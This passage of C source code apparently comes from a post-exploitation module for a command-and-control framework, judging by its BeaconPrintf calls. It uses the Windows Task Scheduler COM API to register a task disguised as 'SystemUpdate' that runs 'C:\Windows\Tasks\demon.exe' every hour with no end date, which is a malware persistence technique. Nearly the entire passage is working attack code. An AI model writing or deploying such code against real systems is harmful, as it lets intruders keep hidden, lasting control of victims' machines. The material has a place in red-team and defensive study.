            // Set interval to 1 hour (PT1H in ISO 8601 duration format)
            bstrInterval = OleAut32$SysAllocString(L"PT1H");
            pRepetitionPattern->lpVtbl->put_Interval(pRepetitionPattern, bstrInterval);
            
            // Set duration to indefinite (empty string means indefinite)
            // Or you can set a specific duration like "P1D" for 1 day
            pRepetitionPattern->lpVtbl->put_StopAtDurationEnd(pRepetitionPattern, VARIANT_FALSE);
        }
    }
    
    // Create exec action
    hr = pTask->lpVtbl->get_Actions(pTask, &pActionCollection);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get action collection: 0x%x\n", hr);
        goto cleanup;
    }
    
    hr = pActionCollection->lpVtbl->Create(pActionCollection, TASK_ACTION_EXEC, &pAction);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create action: 0x%x\n", hr);
        goto cleanup;
    }
    
    hr = pAction->lpVtbl->QueryInterface(pAction, &IID_IExecAction, (void**)&pExecAction);
    if (SUCCEEDED(hr)) {
        bstrExecutable = OleAut32$SysAllocString(L"C:\\Windows\\Tasks\\demon.exe");
        pExecAction->lpVtbl->put_Path(pExecAction, bstrExecutable);
    }
    
    // Register the task
    bstrTaskName = OleAut32$SysAllocString(L"SystemUpdate");
    
    hr = pRootFolder->lpVtbl->RegisterTaskDefinition(
        pRootFolder,
        bstrTaskName,
        pTask,
        TASK_CREATE_OR_UPDATE,
        vtEmpty,
        vtEmpty,
        TASK_LOGON_INTERACTIVE_TOKEN,
        vtEmpty,
        &pRegisteredTask
    );
    
    if (SUCCEEDED(hr)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Scheduled task created successfully\n");
        BeaconPrintf(CALLBACK_OUTPUT, "[+] First execution in 5 minutes, then every hour\n");
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to register task: 0x%x\n", hr);
    }

cleanup:
    // Cleanup COM objects
    if (pRegisteredTask) pRegisteredTask->lpVtbl->Release(pRegisteredTask);
    if (pExecAction) pExecAction->lpVtbl->Release(pExecAction);
    if (pAction) pAction->lpVtbl->Release(pAction);
    if (pActionCollection) pActionCollection->lpVtbl->Release(pActionCollection);
    if (pRepetitionPattern) pRepetitionPattern->lpVtbl->Release(pRepetitionPattern);
    if (pTimeTrigger) pTimeTrigger->lpVtbl->Release(pTimeTrigger);
    if (pTrigger) pTrigger->lpVtbl->Release(pTrigger);
    if (pTriggerCollection) pTriggerCollection->lpVtbl->Release(pTriggerCollection);
    if (pSettings) pSettings->lpVtbl->Release(pSettings);
    if (pPrincipal) pPrincipal->lpVtbl->Release(pPrincipal);
    if (pRegInfo) pRegInfo->lpVtbl->Release(pRegInfo);
    if (pTask) pTask->lpVtbl->Release(pTask);
    if (pRootFolder) pRootFolder->lpVtbl->Release(pRootFolder);
    if (pService) pService->lpVtbl->Release(pService);
    
    // Cleanup BSTRs
    if (bstrTaskName) OleAut32$SysFreeString(bstrTaskName);
    if (bstrExecutable) OleAut32$SysFreeString(bstrExecutable);
    if (bstrStartBoundary) OleAut32$SysFreeString(bstrStartBoundary);
    if (bstrAuthor) OleAut32$SysFreeString(bstrAuthor);
    if (bstrRoot) OleAut32$SysFreeString(bstrRoot);
    if (bstrInterval) OleAut32$SysFreeString(bstrInterval);
    
    OleAut32$VariantClear(&varPassword);
    OleAut32$VariantClear(&vtEmpty);
    
    OLE32$CoUninitialize();
}
